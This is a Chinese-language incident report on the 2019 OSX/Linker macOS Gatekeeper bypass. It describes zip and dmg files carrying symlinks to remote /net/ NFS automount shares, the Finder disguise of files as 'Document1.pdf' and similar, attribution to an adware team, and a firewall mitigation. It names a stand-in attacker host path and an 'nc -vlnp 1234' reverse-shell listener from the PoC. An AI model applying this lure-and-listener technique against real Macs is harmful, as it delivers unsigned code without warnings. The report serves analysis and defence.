# [事件] OSX.Linker构造指向远程NFS自动挂载目录的符号链接磁盘映像诱导双击绕过Gatekeeper零日案

* **攻击类型**：高危权限诱导 · 符号链接诱骗 + 远程 NFS 自动挂载（`/net/`）+ Gatekeeper 安全位置绕过零日漏洞
* **活跃时间与地区**：2019 年 2 月至 2019 年 6 月（独立安全研究员 Filippo Cavallarin 于 2019-02-22 向苹果报告该漏洞，90 天未获修补后于 2019 年 5 月底公开技术细节与 PoC；Intego 研究员 Joshua Long 于 2019 年 6 月在 VirusTotal 发现 4 个实战利用该绕过的 `.dmg` 样本 `OSX/Linker`，2019-06-25 公开报道） · 全球范围 macOS 平台（截至披露时发现 4 个测试/侦察阶段 `.dmg` 样本，尚未观察到大规模在野投递真实恶意载荷）
* **涉事软件与样本**：
  * **恶意家族**：`OSX/Linker`（Intego 根据其中一个样本所带的 Apple Developer ID 签名及构造特征，溯源归因于 `OSX/Surfbuyer` 广告软件开发团队）
  * **利用载体**：磁盘映像（`.dmg`）与 ZIP 压缩包（`.zip`），内部包含指向 `/net/<远程主机>/<共享目录>` 的符号链接（symlink）
  * **利用的系统机制**：macOS Gatekeeper（将外置驱动器与网络共享默认视为「安全位置」免予签名及公证检查）与 macOS `automount`（访问 `/net/` 前缀路径时自动以 NFS 协议挂载远程共享目录）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：构造指向 `/net/` 远程自动挂载点的伪装压缩包或磁盘映像

* **行为序列与强迫交互**：
  1. 攻击者将目标恶意应用程序托管于自控的远程 NFS 共享目录中。
  2. 按照 Filippo Cavallarin 披露的绕过原理（`.zip` 归档可携带指向任意位置的符号链接）及其演进形态（`OSX/Linker` 团队将其改造为 4 个 `.dmg` 磁盘映像，其中一个甚至带有有效 Apple Developer ID 签名），攻击者在归档或映像内植入指向 `/net/<attacker-server>/<sharedfolder>/` 的符号链接，并结合诱饵图标与文件名诱导打开。
  3. 当样本处于测试侦察期时（如 `OSX/Linker` 上传至 VirusTotal 的 4 个样本），远程服务器尚未下发实际恶意载荷，但一旦服务端替换对应文件即可立即转为真实攻击。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术。

#### 阶段 2：访达视觉隐藏机制掩护符号链接双击跳转

* **行为序列与强迫交互**：
  1. 受害者打开 `.zip` 压缩包或挂载 `.dmg` 磁盘映像后，在访达（Finder）窗口中看到带有正常文档或应用程序外观的入口项（在 Cavallarin 的视频演示中呈现为看似普通文档的 `Document1.pdf` 至 `Document5.pdf`）。
  2. 由于 Finder 默认设计会隐藏 `.app` 扩展名且不在窗口标题栏显示完整路径，受害者双击该入口或沿符号链接进入目录时，无法从界面感知自己已从本地磁盘跳转至远程网络共享路径。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（攻击者利用访达默认隐藏 `.app` 扩展名与窗口标题栏完整路径的特性，将指向远程 NFS 共享的符号链接目录伪装呈现为常规文档列表，如 PoC 演示中的 `Document1.pdf` 等条目）。

#### 阶段 3：触发 `automount` 静默挂载远程 NFS 共享并跳过 Gatekeeper 校验

* **行为序列与强迫交互**：
  1. 当受害者打开归档并双击触发指向 `/net/` 特殊路径的符号链接（等效于访问 `/net/evil-attacker.com/sharedfolder/`）时，macOS 底层 `automount` 服务自动通过 NFS 协议连接远程攻击者服务器并静默挂载对应共享目录。
  2. 正常情况下，从互联网浏览器下载的未签名或未公证应用会携带隔离属性并触发 Gatekeeper 阻止或弹窗提示用户确认；但 Gatekeeper 的架构设计将外部 USB/硬盘驱动器与网络共享视作“安全位置（safe locations）”。
  3. 因此，从该远程 NFS 自动挂载目录直接启动的可执行文件或应用完全不会触发 Gatekeeper 的代码签名校验与任何首次运行安全警告弹窗，也无需请求用户额外显式授权。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（攻击核心正是在于全程不触发任何 Gatekeeper 警示框或授权弹窗）。

#### 阶段 4：在“受信任”挂载目录静默执行远程非信任载荷

* **行为序列与强迫交互**：
  1. 受害者在看似正常的访达目录视图中双击恶意条目后，系统直接执行远程 NFS 共享目录上的未签名恶意程序。
  2. 在 Filippo Cavallarin 的 PoC 演示中，用户点击伪装文档后攻击者控制端（`nc -vlnp 1234`）立即获得目标 macOS 主机（`Darwin pbook.local 17.7.0`）的交互式 Shell（`sh-3.2$`）。
  3. Intego 指出，`OSX/Linker` 在 `2019 年 6 月` 的 4 个样本虽暂未在服务端挂载真实木马、尚处于检测与免杀侦察阶段，但只要攻击者在远程服务器将预设路径替换为真实恶意应用即可完成无弹窗载荷投递。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（报告原图）：PoC 演示中受害者在 Finder 点击挂载目录内的伪装文档文件（Document1.pdf 等），攻击者监听端口随即成功获取目标 macOS 反向 Shell](../../assets/report_screenshots/p1_perm/thehackernews-com-e3a726a25e_ea34e8d4.png)

---

### 真实样本静态逆向与代码对抗特征

* **路径触发原语（macOS `automount` + NFS）**：
  * 任何指向 `/net/<remote_host>/<sharedfolder>/` 的路径访问（例如 `ls /net/evil-attacker.com/sharedfolder/`）均会驱动 macOS `automount` 服务通过 NFS 协议自动挂载远程共享卷。
  * Gatekeeper 将网络共享卷归类为“safe locations”，跳过代码签名校验及首次运行隔离弹窗。
* **载体演进与归因特征**：
  * 原始 PoC 采用 `.zip` 压缩包封装符号链接；`OSX/Linker` 实战化测试样本则改用 `.dmg` 磁盘映像验证该漏洞在磁盘映像载体上的通用性。
  * Intego 发现其中一个 `.dmg` 样本附带有效 Apple Developer ID 签名，并结合构造特征确认其出自 `OSX/Surfbuyer` 广告软件团伙之手。
* **临时缓解建议（研究人员披露）**：
  * Filippo Cavallarin 于 2019-02-22 上报 Apple 后超 90 天未获补丁修复，其建议网络管理员在边界防火墙阻断对外部 IP 的 NFS 通信。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [New Mac Malware OSX/Linker Exploits Gatekeeper Bypass Bug that Apple Left Unpatched](https://thehackernews.com/2019/06/macos-malware-gatekeeper.html)
